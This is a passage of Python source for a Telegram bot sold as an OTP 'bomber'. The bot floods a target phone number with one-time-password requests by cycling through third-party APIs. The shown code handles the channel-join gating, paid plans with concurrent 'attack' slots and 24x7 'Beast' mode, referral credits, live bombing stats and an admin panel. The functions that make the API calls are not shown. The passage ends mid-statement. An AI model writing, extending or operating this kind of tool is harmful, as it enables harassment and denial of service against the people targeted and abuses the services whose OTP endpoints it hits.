    return [ch for ch in BOT_SETTINGS.get("force_join_channels", []) if ch.get("enabled", True)]

def _check_single_channel(bot, user_id, channel):
    try:
        chat_id = channel.get("chat_id")
        if not chat_id:
            return "not_joined"
        if user_id in ADMIN_IDS:
            return "ok"
        try:
            member = bot.get_chat_member(chat_id, user_id)
            if member.status in ['member', 'administrator', 'creator']:
                return "ok"
            return "not_joined"
        except:
            return "not_joined"
    except:
        return "not_joined"

def _is_user_in_channel(bot, user_id):
    channels = _get_active_channels()
    if not channels:
        return "ok"
    for channel in channels:
        status = _check_single_channel(bot, user_id, channel)
        if status == "not_joined":
            return "not_joined"
    return "ok"

def _build_join_keyboard(check_btn_text="✅ I Have Joined"):
    channels = _get_active_channels()
    kb = InlineKeyboardMarkup(row_width=2)
    ch_buttons = []
    for ch in channels:
        name = ch.get("name") or ch.get("username") or "📢 Channel"
        link = ch.get("link") or ""
        if link:
            ch_buttons.append(InlineKeyboardButton(f"📢 {name}", url=link))
    for i in range(0, len(ch_buttons), 2):
        pair = ch_buttons[i:i+2]
        if pair:
            kb.row(*pair)
    kb.add(InlineKeyboardButton(check_btn_text, callback_data="fj_check"))
    return kb

def force_join_gate(message_or_call, bot, is_call=False):
    if is_call:
        user_id = message_or_call.from_user.id
        chat_id = message_or_call.message.chat.id
    else:
        user_id = message_or_call.from_user.id
        chat_id = message_or_call.chat.id
    
    if is_maintenance() and user_id not in ADMIN_IDS:
        try:
            bot.send_message(chat_id, "🔧 *Bot is under maintenance!*\n\nPlease try again later.", parse_mode='Markdown')
        except:
            pass
        return False
    
    if user_id in ADMIN_IDS:
        db.update_user(user_id, 'verified', 1)
        return True
    
    if not BOT_SETTINGS.get("verification_required", True):
        db.update_user(user_id, 'verified', 1)
        return True
    
    user = db.get_user(user_id)
    if user and user[5] == 1:
        status = _is_user_in_channel(bot, user_id)
        if status == "ok":
            return True
        else:
            db.update_user(user_id, 'verified', 0)
    
    status = _is_user_in_channel(bot, user_id)
    if status == "ok":
        db.update_user(user_id, 'verified', 1)
        return True
    
    db.update_user(user_id, 'verified', 0)
    kb = _build_join_keyboard()
    channels = _get_active_channels()
    join_list = ""
    for ch in channels:
        name = ch.get("name") or ch.get("username") or "Channel"
        join_list += f"📢 *{name}*\n"
    text = f"""🔒 *Verification Required!*

Before using the bot, please join our channel:

{join_list}

👇 Click the button below to join, then press *I Have Joined*."""
    
    try:
        bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=kb)
    except:
        try:
            bot.send_message(chat_id, text, reply_markup=kb)
        except:
            pass
    
    if is_call:
        try:
            bot.answer_callback_query(message_or_call.id, "❌ Please join the channel first!", show_alert=True)
        except:
            pass
    
    return False

def handle_fj_check(call, bot):
    user_id = call.from_user.id
    status = _is_user_in_channel(bot, user_id)
    
    if status == "ok":
        db.update_user(user_id, 'verified', 1)
        try:
            bot.answer_callback_query(call.id, "✅ Verified Successfully!", show_alert=True)
        except:
            pass
        show_main_menu(call.message.chat.id, bot, call.message.message_id, edit=True)
    else:
        try:
            bot.answer_callback_query(call.id, "❌ You haven't joined yet!", show_alert=True)
        except:
            pass
        kb = _build_join_keyboard("✅ Try Again")
        try:
            bot.edit_message_text(
                "❌ *You haven't joined yet!*\n\nPlease join the channel first, then click *Try Again*.",
                call.message.chat.id,
                call.message.message_id,
                parse_mode='Markdown',
                reply_markup=kb
            )
        except:
            pass

# ====== MAIN MENU ======
def show_main_menu(chat_id, bot, message_id=None, edit=False):
    if is_maintenance():
        try:
            bot.send_message(chat_id, "🔧 *Bot is under maintenance!*\n\nPlease try again later.", parse_mode='Markdown')
        except:
            pass
        return
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💣 Start Bomb", callback_data="start_bomb"),
        InlineKeyboardButton("👤 My Account", callback_data="my_account")
    )
    keyboard.add(
        InlineKeyboardButton("🔑 Redeem", callback_data="redeem"),
        InlineKeyboardButton("⭐ Premium", callback_data="premium")
    )
    keyboard.add(
        InlineKeyboardButton("📊 Stats", callback_data="stats"),
        InlineKeyboardButton("❓ Help", callback_data="help")
    )
    
    user = db.get_user(chat_id)
    if user and user[0] in ADMIN_IDS:
        keyboard.add(InlineKeyboardButton("🔐 Admin Panel", callback_data="admin_panel"))
    
    welcome_text = """🙌 *Welcome to Shadow Mixx Bomber Bot!* 💣

This advanced bot allows you to send multiple OTP requests to a target number.

⚠️ Use responsibly and at your own risk."""
    
    if edit and message_id:
        try:
            bot.edit_message_text(welcome_text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
        except:
            bot.send_message(chat_id, welcome_text, parse_mode='Markdown', reply_markup=keyboard)
    else:
        bot.send_message(chat_id, welcome_text, parse_mode='Markdown', reply_markup=keyboard)

def show_admin_panel(chat_id, bot, message_id=None, edit=False):
    text = """🔐 *ADMIN PANEL*

Choose an option:"""
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("👤 User Info", callback_data="admin_user_info"),
        InlineKeyboardButton("📊 Bomb History", callback_data="admin_bomb_history")
    )
    keyboard.add(
        InlineKeyboardButton("🔑 Generate Code", callback_data="admin_gen_code"),
        InlineKeyboardButton("📈 All Stats", callback_data="admin_all_stats")
    )
    keyboard.add(
        InlineKeyboardButton("➕ Give Credits", callback_data="admin_give_credits"),
        InlineKeyboardButton("➖ Remove Credits", callback_data="admin_remove_credits")
    )
    keyboard.add(
        InlineKeyboardButton("🔄 Reset Credits", callback_data="admin_reset_credits"),
        InlineKeyboardButton("🔥 Beast Control", callback_data="admin_beast_control")
    )
    keyboard.add(
        InlineKeyboardButton("✅ Verify User", callback_data="admin_verify_user"),
        InlineKeyboardButton("📋 View All History", callback_data="admin_view_all_history")
    )
    keyboard.add(
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
        InlineKeyboardButton("🔧 Maintenance", callback_data="admin_maintenance")
    )
    keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
    
    if edit and message_id:
        try:
            bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
        except:
            bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=keyboard)
    else:
        bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=keyboard)

# ====== BOT SETUP ======
def setup_bot():
    bot = TeleBot(BOT_TOKEN)
    
    @bot.message_handler(commands=['start'])
    def start_command(message):
        if is_maintenance() and message.from_user.id not in ADMIN_IDS:
            bot.reply_to(message, "🔧 *Bot is under maintenance!*\n\nPlease try again later.", parse_mode='Markdown')
            return
        
        user_id = message.from_user.id
        username = message.from_user.username or ""
        
        user = db.get_user(user_id)
        if not user:
            db.create_user(user_id, username)
        
        if message.text and ' ' in message.text:
            try:
                args = message.text.split(' ', 1)[1]
                if args.startswith('ref_'):
                    ref_id = int(args.replace('ref_', ''))
                    if ref_id != user_id:
                        user = db.get_user(ref_id)
                        if user:
                            db.update_user(ref_id, 'credits', user[2] + 3)
                            db.update_user(ref_id, 'referrals', user[9] + 1)
                            try:
                                bot.send_message(
                                    ref_id,
                                    f"🎉 *New Referral!*\n\n@{username} joined using your link!\nYou earned +3 credits! 💎",
                                    parse_mode='Markdown'
                                )
                            except:
                                pass
            except:
                pass
        
        if not force_join_gate(message, bot):
            return
        
        show_main_menu(message.chat.id, bot)
    
    @bot.callback_query_handler(func=lambda call: True)
    def callback_handler(call):
        user_id = call.from_user.id
        chat_id = call.message.chat.id
        message_id = call.message.message_id
        
        if call.data.startswith("stop_"):
            phone = call.data.replace("stop_", "")
            task_id = f"{chat_id}_{phone}"
            if task_id in active_bombings:
                active_bombings[task_id]["running"] = False
                if user_id in USER_ACTIVE_NUMBERS and phone in USER_ACTIVE_NUMBERS[user_id]:
                    USER_ACTIVE_NUMBERS[user_id].remove(phone)
                
                # Stop all APIs
                stop_results = stop_all_bombings(phone)
                stop_msg = "\n".join([f"{name}: {'✅' if status else '❌'}" for name, status in stop_results.items() if isinstance(status, bool)])
                
                bot.answer_callback_query(call.id, f"🛑 Stopped bombing for {phone}!", show_alert=True)
                try:
                    bot.edit_message_text(f"""🛑 *Bombing stopped for* `{phone}`

📊 *Stop Results:*
{stop_msg}""", chat_id, message_id, parse_mode='Markdown')
                except:
                    pass
            else:
                bot.answer_callback_query(call.id, "❌ No active bombing for this number!", show_alert=True)
            return
        
        if call.data.startswith("refresh_"):
            phone = call.data.replace("refresh_", "")
            task_id = f"{chat_id}_{phone}"
            if task_id in active_bombings:
                stats = active_bombings[task_id]["stats"]
                elapsed = time.time() - active_bombings[task_id]["start_time"]
                progress = bomb_stats.get(task_id, {}).get("progress", 0)
                is_premium = bomb_stats.get(task_id, {}).get("is_premium", False)
                
                bar_length = 20
                filled = int(bar_length * progress / 100)
                bar = "█" * filled + "░" * (bar_length - filled)
                
                if is_premium:
                    text = f"""🔥 *PREMIUM CYCLIC BOMBING*

📱 Target: `{phone}`
🔄 Cycles: `{stats['cycle']}`
⏱️ Running: `{int(elapsed // 60)}m {int(elapsed % 60)}s`
✅ Success: `{stats['success']}`
❌ Failed: `{stats['failed']}`
📊 Rate: `{stats['success'] / elapsed:.1f}/s`

📈 Progress: `{progress}%`
`{bar}`
⚡ All {len(ALL_APIS)} APIs hitting every 3 minutes!"""
                else:
                    text = f"""📊 *LIVE BOMBING STATS*

📱 Target: `{phone}`
⏱️ Running: `{int(elapsed // 60)}m {int(elapsed % 60)}s`
✅ Success: `{stats['success']}`
❌ Failed: `{stats['failed']}`
📊 Progress: `{progress}%`
`{bar}`

Status: *RUNNING*"""
                
                keyboard = InlineKeyboardMarkup()
                keyboard.add(
                    InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{phone}"),
                    InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{phone}")
                )
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                bot.answer_callback_query(call.id, "🔄 Refreshed!", show_alert=False)
            else:
                bot.answer_callback_query(call.id, "❌ No active bombing!", show_alert=True)
            return
        
        if call.data == "fj_check":
            handle_fj_check(call, bot)
            return
        
        if is_maintenance() and call.from_user.id not in ADMIN_IDS:
            bot.answer_callback_query(call.id, "🔧 Bot is under maintenance!", show_alert=True)
            return
        
        if not force_join_gate(call, bot, is_call=True):
            return
        
        user = db.get_user(user_id)
        
        # ====== START BOMB ======
        if call.data == "start_bomb":
            bot.answer_callback_query(call.id)
            user = db.get_user(user_id)
            
            is_premium = is_user_premium(user)
            is_beast = user and user[11] == 1 and user[8] == "beast"
            
            if is_beast:
                text = """🔥 *BEAST PRO MODE ACTIVATED!*

Unlimited 24x7 bombing.
Enter phone number:

📱 Example: `9876543210`"""
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="back_to_menu"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "beast_bomb"}
            
            elif is_premium:
                plan_type = user[8]
                total_slots = PLANS[plan_type]["slots"]
                duration = PLANS[plan_type]["duration"]
                available_slots = get_available_slots(user_id, total_slots)
                
                if available_slots <= 0:
                    text = f"""❌ *All Slots Full!*

You have used all `{total_slots}` slots.
Current active bombings: `{total_slots}`

⏳ Wait for some bombings to complete or stop them manually.

📊 Click Stats to view active bombings."""
                    keyboard = InlineKeyboardMarkup()
                    keyboard.add(
                        InlineKeyboardButton("📊 View Stats", callback_data="stats"),
                        InlineKeyboardButton("🔙 Back", callback_data="back_to_menu")
                    )
                    try:
                        bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                    except:
                        pass
                    return
                
                text = f"""🎛️ *Bulk MIX*

⚡ Slots available: `{available_slots}` / `{total_slots}`

Enter up to `{available_slots}` phone numbers separated by commas:
📱 Example: `9876543210,9123456789`

⚠️ Extra numbers beyond your task limit will be removed automatically.

⏰ Auto Duration: `{duration}` hours
⚡ All {len(ALL_APIS)} APIs hitting every 3 minutes!"""
                
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="back_to_menu"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "premium_bomb", "slots": available_slots, "duration": duration, "total_slots": total_slots}
            
            else:
                if user and user[2] < 1:
                    text = f"""❌ *Insufficient Credits!*

You need 1 credit to bomb.
Current Credits: `{user[2]}`

🔑 Get credits by:
• Referral: +3 credits
• Premium Plan: Unlimited credits
• Redeem code"""
                    keyboard = InlineKeyboardMarkup()
                    keyboard.add(
                        InlineKeyboardButton("🔑 Get Premium", callback_data="premium"),
                        InlineKeyboardButton("🔗 Referral", callback_data="my_account")
                    )
                    keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                    try:
                        bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                    except:
                        pass
                    return
                
                text = f"""📱 *Enter Target Phone Number*

10 digits only.
📱 Example: `9876543210`

💎 Credits: `{user[2]}`
⚠️ 1 credit will be deducted"""
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="back_to_menu"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "free_bomb"}
        
        # ====== MY ACCOUNT ======
        elif call.data == "my_account":
            user = db.get_user(user_id)
            if user:
                bomb_count = len(BOMBED_NUMBERS.get(user_id, []))
                
                beast_status = "🔥 Active" if user[11] == 1 and user_id in beast_mode_users and beast_mode_users[user_id].get("active", False) else "❌ Inactive"
                premium_status = "✅ Active" if is_user_premium(user) else "❌ Inactive"
                
                text = f"""👤 *MY ACCOUNT*

🆔 ID: `{user[0]}`
👤 @{user[1] or 'No username'} 
💎 Credits: `{user[2]}`
⭐ Plan: `{user[3]}`
⭐ Premium: `{premium_status}`
🔥 Beast: `{beast_status}`
✅ Verified: `{'✅' if user[5] else '❌'}`
📅 Joined: `{user[6]}`

📊 Total Bombed Numbers: `{bomb_count}`
👥 Referrals: `{user[9]}`

🔗 Referral Link:
`https://t.me/{BOT_USERNAME}?start=ref_{user[0]}`

💎 +3 credits per referral!"""
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
        
        # ====== REDEEM ======
        elif call.data == "redeem":
            text = """🔑 *REDEEM PREMIUM CODE*

Enter your 10-character code:
`STDXXXXXXX` - Standard
`PRMXXXXXXX` - Premium
`ULTXXXXXXX` - Ultimate
`BSTXXXXXXX` - Beast Pro"""
            keyboard = InlineKeyboardMarkup()
            keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="back_to_menu"))
            try:
                bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
            pending_actions[user_id] = {"action": "redeem_code"}
        
        # ====== PREMIUM ======
        elif call.data == "premium":
            text = """🛍️ *OUR PREMIUM PLANS* 🛍️
━━━━━━━━━━━━━━━━━━━

🔹 *STANDARD* - ₹200
`30 Days | 2 Slots | 5 Hours`

🔸 *PREMIUM* - ₹249
`30 Days | 5 Slots | 12 Hours`

💎 *ULTIMATE* - ₹399
`30 Days | 10 Slots | 12 Hours`

━━━━━━━━━━━━━━━━━━━
🔥 *BEAST PRO* - ₹999
`365 Days | Unlimited | 24x7`

━━━━━━━━━━━━━━━━━━━
💳 Contact @S0cialB4nn3rr to buy"""
            keyboard = InlineKeyboardMarkup()
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
            try:
                bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
        
        # ====== STATS ======
        elif call.data == "stats":
            active_numbers = []
            for task_id in active_bombings:
                if task_id.startswith(f"{chat_id}_"):
                    phone = task_id.replace(f"{chat_id}_", "")
                    stats = active_bombings[task_id]["stats"]
                    progress = bomb_stats.get(task_id, {}).get("progress", 0)
                    is_premium = bomb_stats.get(task_id, {}).get("is_premium", False)
                    status = "🟢 Running" if active_bombings[task_id]["running"] else "🔴 Stopped"
                    premium_tag = "⭐" if is_premium else ""
                    active_numbers.append(f"📱 `{phone}` {premium_tag} - {progress}% | ✅{stats['success']} ❌{stats['failed']} | {status}")
            
            user = db.get_user(user_id)
            history = db.get_bombing_history(user_id, 10)
            bomb_count = len(BOMBED_NUMBERS.get(user_id, []))
            
            text = f"""📊 *BOMBING HISTORY*

📈 *Global Stats:*
👥 Users: `{db.get_all_stats()['total_users']}`
💣 Bombed Numbers: `{db.get_all_stats()['total_bombs']}`
⭐ Premium: `{db.get_all_stats()['premium_users']}`
🔥 Beast: `{db.get_all_stats()['beast_users']}`

━━━━━━━━━━━━━━━━━━━
🎯 *Your Stats:*
📱 Numbers Bombed: `{bomb_count}`
💎 Credits: `{user[2] if user else 0}`

━━━━━━━━━━━━━━━━━━━
🔄 *Active Bombings:*"""
            
            if active_numbers:
                text += "\n" + "\n".join(active_numbers[:10])
            else:
                text += "\n`No active bombings`"
            
            text += "\n\n━━━━━━━━━━━━━━━━━━━\n📋 *History:*"
            
            if history:
                for h in history[:10]:
                    phone, start_time, duration, success, failed, status, progress, hid = h
                    status_emoji = "✅" if status == "completed" else "🛑"
                    text += f"\n📱 `{phone}` - {progress}% | ✅{success} ❌{failed} | {duration}min {status_emoji}"
            else:
                text += "\n`No history yet`"
            
            keyboard = InlineKeyboardMarkup(row_width=2)
            buttons = []
            for task_id in active_bombings:
                if task_id.startswith(f"{chat_id}_"):
                    phone = task_id.replace(f"{chat_id}_", "")
                    buttons.append(InlineKeyboardButton(f"🛑 Stop {phone}", callback_data=f"stop_{phone}"))
            
            for i in range(0, len(buttons), 2):
                if i+1 < len(buttons):
                    keyboard.add(buttons[i], buttons[i+1])
                else:
                    keyboard.add(buttons[i])
            
            keyboard.add(
                InlineKeyboardButton("🔄 Refresh", callback_data="stats"),
                InlineKeyboardButton("🗑️ Clear History", callback_data="clear_history")
            )
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
            
            try:
                bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
        
        # ====== HELP ======
        elif call.data == "help":
            text = """❓ *HELP & SUPPORT*

📖 *How to use:*
1️⃣ Join the required channel
2️⃣ Click Start Bomb
3️⃣ Enter phone number

💡 *Features:*
- Free: 5 min bombing (1 credit)
- Premium: Bulk Mix with Cyclic bombing
- Beast: 24x7 unlimited
- Referral: +3 credits
- Live stats: View bombing progress
- History: View all bombing records

⚡ *Commands:*
`/start` - Open menu
`/help` - Help

📞 Support: @S0cialB4nn3rr""
            keyboard = InlineKeyboardMarkup()
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
            try:
                bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
        
        # ====== BACK TO MENU ======
        elif call.data == "back_to_menu":
            show_main_menu(chat_id, bot, message_id, edit=True)
        
        # ====== CLEAR HISTORY ======
        elif call.data == "clear_history":
            keyboard = InlineKeyboardMarkup()
            keyboard.add(
                InlineKeyboardButton("✅ Yes", callback_data="confirm_clear"),
                InlineKeyboardButton("❌ No", callback_data="stats")
            )
            try:
                bot.edit_message_text("⚠️ *Are you sure?*\n\nThis will delete all your bombing history!", chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
            pending_actions[user_id] = {"action": "confirm_clear"}
        
        elif call.data == "confirm_clear":
            db.delete_bombing_history(user_id)
            bot.answer_callback_query(call.id, "✅ History cleared!", show_alert=True)
            try:
                bot.edit_message_text("✅ *History cleared!*", chat_id, message_id, parse_mode='Markdown')
            except:
                pass
            time.sleep(1)
            show_main_menu(chat_id, bot, message_id, edit=True)
        
        # ====== ADMIN PANEL ======
        elif call.data == "admin_panel":
            if user_id not in ADMIN_IDS:
                bot.answer_callback_query(call.id, "❌ Unauthorized!", show_alert=True)
                return
            show_admin_panel(chat_id, bot, message_id, edit=True)
        
        # ====== ADMIN ACTIONS ======
        elif call.data.startswith("admin_"):
            if user_id not in ADMIN_IDS:
                bot.answer_callback_query(call.id, "❌ Unauthorized!", show_alert=True)
                return
            
            if call.data == "admin_user_info":
                text = "📝 *Enter user ID to get info:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_get_user"}
            
            elif call.data == "admin_bomb_history":
                text = "📝 *Enter user ID to see bomb history:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_get_history"}
            
            elif call.data == "admin_gen_code":
                text = "🔑 *Generate Code*\n\nSelect plan:"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(
                    InlineKeyboardButton("🔹 Standard", callback_data="redeem_code_standard"),
                    InlineKeyboardButton("🔸 Premium", callback_data="redeem_code_premium")
                )
                keyboard.add(
                    InlineKeyboardButton("💎 Ultimate", callback_data="redeem_code_ultimate"),
                    InlineKeyboardButton("🔥 Beast", callback_data="redeem_code_beast")
                )
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
            
            elif call.data == "admin_broadcast":
                text = "📢 *Broadcast Message*\n\nSend your broadcast message:"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_broadcast"}
            
            elif call.data == "admin_maintenance":
                status = toggle_maintenance()
                bot.answer_callback_query(call.id, f"🔧 Maintenance Mode: {'ON' if status else 'OFF'}", show_alert=True)
                try:
                    bot.edit_message_text(f"✅ *Maintenance Mode: {'ON' if status else 'OFF'}*", chat_id, message_id, parse_mode='Markdown')
                except:
                    pass
                time.sleep(1)
                show_admin_panel(chat_id, bot, message_id, edit=True)
            
            elif call.data == "admin_give_credits":
                text = "📝 *Enter user ID and credits to give:*\n\nExample: `123456789 50`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_give_credits"}
            
            elif call.data == "admin_remove_credits":
                text = "📝 *Enter user ID and credits to remove:*\n\nExample: `123456789 20`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_remove_credits"}
            
            elif call.data == "admin_all_stats":
                stats = db.get_all_stats()
                text = f"""*ALL STATS*

👥 Users: `{stats['total_users']}`
💣 Bombed Numbers: `{stats['total_bombs']}`
⭐ Premium: `{stats['premium_users']}`
🔥 Beast: `{stats['beast_users']}`
✅ Verified: `{stats['verified_users']}`
💎 Credits: `{stats['total_credits']}`
🔄 Active: `{len(active_bombings)}`
🔧 Maintenance: `{'ON' if is_maintenance() else 'OFF'}`"""
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
            
            elif call.data == "admin_reset_credits":
                text = "📝 *Enter user ID to reset credits:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_reset"}
            
            elif call.data == "admin_beast_control":
                text = "📝 *Enter user ID to toggle beast mode:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_beast_toggle"}
            
            elif call.data == "admin_verify_user":
                text = "📝 *Enter user ID to verify:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_verify"}
            
            elif call.data == "admin_view_all_history":
                text = "📝 *Enter user ID to view all history:*\n\nExample: `123456789`"
                keyboard = InlineKeyboardMarkup()
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
                pending_actions[user_id] = {"action": "admin_view_history"}
        
        # ====== GENERATE REDEEM CODE ======
        elif call.data.startswith("redeem_code_"):
            if user_id not in ADMIN_IDS:
                bot.answer_callback_query(call.id, "❌ Unauthorized!", show_alert=True)
                return
            plan_type = call.data.replace("redeem_code_", "")
            text = f"📝 *Enter days for {plan_type} plan:*\n\nExample: `30`"
            keyboard = InlineKeyboardMarkup()
            keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="admin_panel"))
            try:
                bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
            except:
                pass
            pending_actions[user_id] = {"action": "admin_set_days", "plan_type": plan_type}
    
    @bot.message_handler(func=lambda message: True)
    def handle_messages(message):
        user_id = message.from_user.id
        chat_id = message.chat.id
        text = message.text.strip()
        
        if is_maintenance() and user_id not in ADMIN_IDS:
            bot.reply_to(message, "🔧 *Bot is under maintenance!*\n\nPlease try again later.", parse_mode='Markdown')
            return
        
        if user_id not in pending_actions:
            show_main_menu(chat_id, bot)
            return
        
        action = pending_actions[user_id]["action"]
        
        # ====== REDEEM CODE ======
        if action == "redeem_code":
            code = text.upper()
            result = db.verify_redeem_code(code, user_id)
            
            if result:
                plan_type = result["plan_type"]
                days = int(result["days"]) if result["days"] else 30
                plan = PLANS[plan_type]
                
                db.update_user_multi(user_id, 
                    plan=plan["name"], 
                    status="ACTIVE", 
                    plan_type=plan_type,
                    premium_expiry=(datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
                )
                
                if plan_type == "beast":
                    db.update_user(user_id, 'beast_mode', 1)
                    beast_mode_users[user_id] = {"active": True, "start_time": time.time()}
                
                user = db.get_user(user_id)
                premium_expiry = user[7] if user else "N/A"
                
                msg = f"""✅ *PREMIUM ACTIVATED!*

💎 Plan: {plan['emoji']} {plan['name']}
💰 Price: {plan['price']}
⚙️ Concurrent Attacks: {plan['slots']}
⏰ Auto Duration: {plan['duration']} Hours
📅 Expiry: {premium_expiry}

🎉 Enjoy unlimited bombing!"""
                
                bot.reply_to(message, msg, parse_mode='Markdown')
            else:
                bot.reply_to(message, "❌ *Invalid or used code!*", parse_mode='Markdown')
            
            del pending_actions[user_id]
            time.sleep(1)
            show_main_menu(chat_id, bot)
            return
        
        # ====== BROADCAST ======
        if action == "admin_broadcast":
            if user_id not in ADMIN_IDS:
                bot.reply_to(message, "❌ Unauthorized!", parse_mode='Markdown')
                del pending_actions[user_id]
                return
            
            users = db.get_all_users()
            success_count = 0
            fail_count = 0
            
            bot.reply_to(message, f"📢 *Broadcasting to {len(users)} users...*", parse_mode='Markdown')
            
            for user in users:
                try:
                    bot.send_message(user[0], f"📢 *Broadcast Message*\n\n{text}", parse_mode='Markdown')
                    success_count += 1
                except:
                    fail_count += 1
                time.sleep(0.05)
            
            bot.reply_to(message, f"✅ *Broadcast Complete!*\n\n✅ Success: {success_count}\n❌ Failed: {fail_count}", parse_mode='Markdown')
            del pending_actions[user_id]
            show_admin_panel(chat_id, bot)
            return
        
        # ====== FREE BOMB ======
        if action == "free_bomb":
            user = db.get_user(user_id)
            if user and user[2] < 1:
                bot.reply_to(message, "❌ *Insufficient credits!*", parse_mode='Markdown')
                del pending_actions[user_id]
                show_main_menu(chat_id, bot)
                return
            
            if len(text) != 10 or not text.isdigit():
                bot.reply_to(message, "❌ *Invalid! Enter 10 digits.*", parse_mode='Markdown')
                return
            
            if user and user[3] == "FREE":
                db.update_user(user_id, 'credits', user[2] - 1)
            
            processing_text = f"""🔄 *PROCESSING BOMB*

📱 Target: `{text}`
⏱️ Time: `0m 0s`
✅ Success: `0`
❌ Failed: `0`
📊 Progress: `0%`
`░░░░░░░░░░░░░░░░░░░░`

Status: *STARTING...*"""
            
            keyboard = InlineKeyboardMarkup()
            keyboard.add(
